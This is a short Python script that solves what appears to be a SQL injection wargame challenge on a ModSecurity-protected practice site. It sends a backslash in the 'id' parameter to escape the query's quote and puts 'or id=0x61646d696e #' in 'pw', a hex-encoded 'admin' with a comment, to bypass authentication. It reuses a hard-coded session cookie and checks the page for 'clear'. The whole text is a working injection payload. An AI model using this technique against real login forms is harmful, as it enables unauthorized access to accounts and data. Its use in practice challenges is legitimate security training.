import requests

url = "https://modsec.rubiya.kr/chall/death_0128e8a86066ca4f148444f0e99f4707.php"

res = requests.get(url, params={
    'id': '\\',
    'pw': 'or id=0x61646d696e #'
}, cookies={'PHPSESSID': '63bga6m2e2u6lk6v5tijlodtg3'})

if "clear" in res.text.lower():
    print("> Success")